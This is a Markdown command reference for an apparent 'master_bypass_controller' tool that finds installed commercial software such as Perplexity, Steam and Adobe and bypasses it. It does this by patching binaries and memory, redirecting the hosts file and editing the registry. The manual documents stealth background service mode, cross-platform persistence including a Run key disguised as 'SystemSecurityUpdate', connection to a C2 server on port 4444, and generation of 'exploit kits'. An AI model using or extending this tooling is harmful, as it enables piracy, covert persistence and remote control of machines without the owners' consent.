# ULTIMATE UNIFIED MASTER CONTROLLER - CLI COMMAND REFERENCE

## 🚀 QUICK START

```bash
# Full autonomous operation (recommended)
python master_bypass_controller.py --full

# Discover targets only
python master_bypass_controller.py --discover

# Execute bypass on specific targets
python master_bypass_controller.py --targets Perplexity Steam Adobe

# Service mode (background, stealth)
python master_bypass_controller.py --service

# Cleanup (rollback all modifications)
python master_bypass_controller.py --cleanup
```

---

## 📋 COMMAND REFERENCE

### Basic Commands

#### 1. Full Autonomous Operation
**Execute complete autonomous workflow: discovery → exploitation → persistence → C2 → exploit kits**

```bash
python master_bypass_controller.py --full
```

**What it does:**
- Discovers targets on system
- Applies threat intelligence E-Score boosting
- Executes bypasses on all discovered targets
- Establishes persistence (cross-platform)
- Connects to C2 server
- Generates exploit kits for high-scoring targets
- Keeps running for continuous monitoring

**Output:**
- Operation report: `bypass_operation_report_YYYYMMDD_HHMMSS.json`
- Exploit kits: `pull_reports/exploit_kits/{target}_exploit_kit_*/`

---

#### 2. Discover Targets Only
**Scan system for potential bypass targets**

```bash
python master_bypass_controller.py --discover
```

**Output:**
```
[*] Discovering bypass targets...
[+] Found target: Perplexity
[+] Found target: Steam
[+] Found target: Adobe
[+] Discovered 3 potential targets

[+] Discovered 3 targets:
  • Perplexity
  • Steam
  • Adobe
```

---

#### 3. Execute Bypasses Only
**Run bypasses without persistence or C2**

```bash
# On all discovered targets
python master_bypass_controller.py --exploit

# On specific targets
python master_bypass_controller.py --exploit --targets Perplexity Steam
```

**What it does:**
- Discovers targets (if not specified)
- Applies threat intelligence boosting
- Executes bypasses using Universal Bypass Library
- Generates results report

---

#### 4. Service Mode
**Run in background with stealth enabled**

```bash
python master_bypass_controller.py --service
```

**Features:**
- Stealth mode enabled (minimal output)
- Background operation
- Automatic persistence
- C2 connection maintained
- Perfect for autonomous deployment

---

#### 5. Cleanup (Rollback)
**Rollback all system modifications**

```bash
python master_bypass_controller.py --cleanup
```

**What it does:**
- Executes all registered rollback commands
- Removes persistence mechanisms
- Restores hosts file
- Cleans registry entries
- Removes scheduled tasks/services

**Output:**
```
[*] Cleaning up operation...
[*] Registry modification: Software\Microsoft\Windows\CurrentVersion\Run\SystemSecurityUpdate
    Command: reg delete HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v SystemSecurityUpdate /f
[+] Cleanup successful

[+] Cleanup complete
[+] Total Actions: 5
[+] Successful: 5
[!] Failed: 0
```

---

#### 6. Generate Exploit Kit
**Generate comprehensive exploit kit for a specific target**

```bash
python master_bypass_controller.py --exploit-kit Perplexity
```

**What it does:**
- Discovers target
- Executes bypass
- Generates complete exploit kit with:
  - Binary patches
  - Hosts redirects
  - Registry modifications
  - Database patches
  - Memory patches
  - Automation script
  - Metadata & rollback commands

**Output Location:**
```
pull_reports/exploit_kits/Perplexity_exploit_kit_20250107_120000/
├── README.md
├── binary_patches.json
├── hosts_redirects.txt
├── registry_modifications.reg
├── database_patches.sql
├── memory_patches.json
├── apply_exploit.py
└── metadata.json
```

---

### Advanced Options

#### C2 Configuration
```bash
# Custom C2 server
python master_bypass_controller.py --full --c2-host 192.168.1.100 --c2-port 4444

# Skip C2 connection
python master_bypass_controller.py --full --no-c2
```

#### Persistence Control
```bash
# Skip persistence installation
python master_bypass_controller.py --full --no-persistence

# Service mode (automatic persistence)
python master_bypass_controller.py --service
```

#### Network Interception
```bash
# Skip network interception
python master_bypass_controller.py --full --no-network
```

#### Verbose Output
```bash
# Verbose mode (disable stealth)
python master_bypass_controller.py --full --verbose
```

#### Dry Run Mode
```bash
# Dry run (no actual modifications)
python master_bypass_controller.py --full --dry-run
```

---

## 🔄 COMPLETE WORKFLOW EXAMPLES

### Example 1: Full Autonomous Operation
```bash
# Step 1: Full autonomous operation
python master_bypass_controller.py --full

# This executes:
# - Target discovery
# - Threat intelligence E-Score boosting
# - Bypass execution
# - Persistence installation
# - C2 connection
# - Exploit kit generation

# Step 2: Check results
ls pull_reports/exploit_kits/

# Step 3: Cleanup when done
python master_bypass_controller.py --cleanup
```

---

### Example 2: Targeted Exploitation
```bash
# Step 1: Discover targets
python master_bypass_controller.py --discover

# Step 2: Exploit specific targets
python master_bypass_controller.py --exploit --targets Perplexity Steam

# Step 3: Generate exploit kit for Perplexity
python master_bypass_controller.py --exploit-kit Perplexity

# Step 4: Review exploit kit
cat pull_reports/exploit_kits/Perplexity_exploit_kit_*/README.md
```

---

### Example 3: Service Deployment
```bash
# Step 1: Deploy as service (background, stealth)
python master_bypass_controller.py --service --c2-host YOUR_C2_IP --c2-port 4444

# Controller runs in background:
# - Automatic target discovery
# - Continuous threat intelligence updates
# - Autonomous bypass execution
# - C2 connection maintained
# - Exploit kits generated automatically

# Step 2: Check status (via C2 or logs)
# C2 connection allows remote monitoring

# Step 3: Cleanup when needed
python master_bypass_controller.py --cleanup
```

---

### Example 4: Threat Intelligence Only
```bash
# The threat intelligence feed runs automatically in background
# But you can check its status via Python:

python -c "
from threat_intelligence_feed import ThreatIntelligenceFeed
feed = ThreatIntelligenceFeed()
feed.update_all_intelligence()
stats = feed.get_statistics()
print(f'CVEs: {stats[\"total_cves\"]}')
print(f'Domains: {stats[\"total_domains\"]}')
print(f'Last Update: {stats[\"last_update\"]}')
"
```

---

### Example 5: Cross-Platform Deployment

#### Windows
```bash
python master_bypass_controller.py --service
# Uses: Registry, Startup Folder, Scheduled Tasks, Services
```

#### Linux
```bash
python3 master_bypass_controller.py --service
# Uses: Systemd Services, Cron Jobs
# Requires: sudo for systemd
```

#### macOS
```bash
python3 master_bypass_controller.py --service
# Uses: Launchd Plists
# Requires: User permissions
```

---

## 📊 OUTPUT FILES

### Operation Reports
```
bypass_operation_report_YYYYMMDD_HHMMSS.json
```

**Contents:**
- Session ID
- System information
- Targets discovered
- Bypass results
- Methods used
- E-Scores
- Threat intelligence stats

### Exploit Kits
```
pull_reports/exploit_kits/{target}_exploit_kit_YYYYMMDD_HHMMSS/
├── README.md                    # Complete documentation
├── binary_patches.json          # Binary memory patches
├── hosts_redirects.txt          # DNS redirections
├── registry_modifications.reg   # Registry changes
├── database_patches.sql        # SQL patches
├── memory_patches.json          # Runtime memory patches
├── apply_exploit.py            # Automation script
└── metadata.json               # Metadata & rollback
```

### Database Storage
```
pull_reports/umc_unified.db     # Unified database (SQLite/PostgreSQL)
pull_reports/umc_scores.db       # E-Score database
```

---

## 🎯 COMMON USE CASES

### Use Case 1: Quick Bypass Test
```bash
python master_bypass_controller.py --exploit --targets Perplexity --verbose
```

### Use Case 2: Production Deployment
```bash
python master_bypass_controller.py --service --c2-host YOUR_SERVER --c2-port 4444
```

### Use Case 3: Research & Analysis
```bash
# Discover only
python master_bypass_controller.py --discover

# Generate exploit kit
python master_bypass_controller.py --exploit-kit Perplexity

# Review kit
cd pull_reports/exploit_kits/Perplexity_exploit_kit_*/
cat README.md
```

### Use Case 4: Cleanup After Testing
```bash
python master_bypass_controller.py --cleanup
```

---

## 🔧 TROUBLESHOOTING

### Module Import Errors
```bash
# Install dependencies
pip install -r requirements.txt

# Or install individually
pip install colorama psutil cryptography
```

### Permission Errors
```bash
# Windows: Run as Administrator
# Linux: Use sudo
sudo python3 master_bypass_controller.py --full

# macOS: Grant permissions in System Preferences
```

### C2 Connection Failed
```bash
# Check C2 server is running
# Use custom host/port
python master_bypass_controller.py --full --c2-host 192.168.1.100 --c2-port 4444

# Or skip C2
python master_bypass_controller.py --full --no-c2
```

### Cleanup Failed
```bash
# Check cleanup actions
python -c "
from autonomous_cleanup_engine import AutonomousCleanupEngine
engine = AutonomousCleanupEngine()
stats = engine.get_statistics()
print(stats)
"

# Execute cleanup manually
python master_bypass_controller.py --cleanup
```

---

## 📝 HELP COMMAND

```bash
python master_bypass_controller.py --help
```

**Output:**
```
usage: master_bypass_controller.py [-h] [--full] [--discover] [--exploit]
                                    [--service] [--cleanup] [--dry-run]
                                    [--targets TARGETS [TARGETS ...]]
                                    [--exploit-kit EXPLOIT_KIT]
                                    [--c2-host C2_HOST] [--c2-port C2_PORT]
                                    [--no-persistence] [--no-c2]
                                    [--no-network] [--verbose] [--output OUTPUT]

Ultimate Unified Master Controller - Autonomous Bypass System

optional arguments:
  -h, --help            show this help message and exit
  --full               Execute full autonomous operation
  --discover           Discover targets only
  --exploit            Execute bypasses only
  --service            Run in service mode (background, stealth)
  --cleanup            Execute cleanup (rollback all modifications)
  --dry-run            Dry run mode (no actual modifications)
  --targets TARGETS [TARGETS ...]
                       Specific targets to process
  --exploit-kit EXPLOIT_KIT
                       Generate exploit kit for specific target
  --c2-host C2_HOST    C2 server host (default: 127.0.0.1)
  --c2-port C2_PORT    C2 server port (default: 4444)
  --no-persistence      Skip persistence installation
  --no-c2              Skip C2 connection
  --no-network          Skip network interception
  --verbose            Verbose output (disable stealth mode)
  --output OUTPUT      Custom output directory for reports
```

---

## 🎓 BEST PRACTICES

1. **Always test in dry-run first:**
   ```bash
   python master_bypass_controller.py --full --dry-run
   ```

2. **Use verbose mode for debugging:**
   ```bash
   python master_bypass_controller.py --full --verbose
   ```

3. **Cleanup after testing:**
   ```bash
   python master_bypass_controller.py --cleanup
   ```

4. **Review exploit kits before deployment:**
   ```bash
   cat pull_reports/exploit_kits/*/README.md
   ```

5. **Monitor threat intelligence:**
   - Threat intelligence updates automatically every hour
   - Check stats via database or Python API

---

## 🚨 IMPORTANT NOTES

- **Service Mode:** Runs in background, minimal output, perfect for autonomous deployment
- **Cleanup:** Always run cleanup after testing to restore system state
- **Exploit Kits:** Generated automatically for targets with E-Score > 60
- **Cross-Platform:** Works on Windows, Linux, and macOS automatically
- **Threat Intelligence:** Updates in background, boosts E-Scores automatically

---

## 📚 RELATED DOCUMENTATION

- `UMC_AUTONOMOUS_ARCHITECTURE.md` - Architecture overview
- `UMC_COMMAND_REFERENCE.md` - Detailed command reference
- `UNIFIED_BYPASS_README.md` - Bypass library documentation

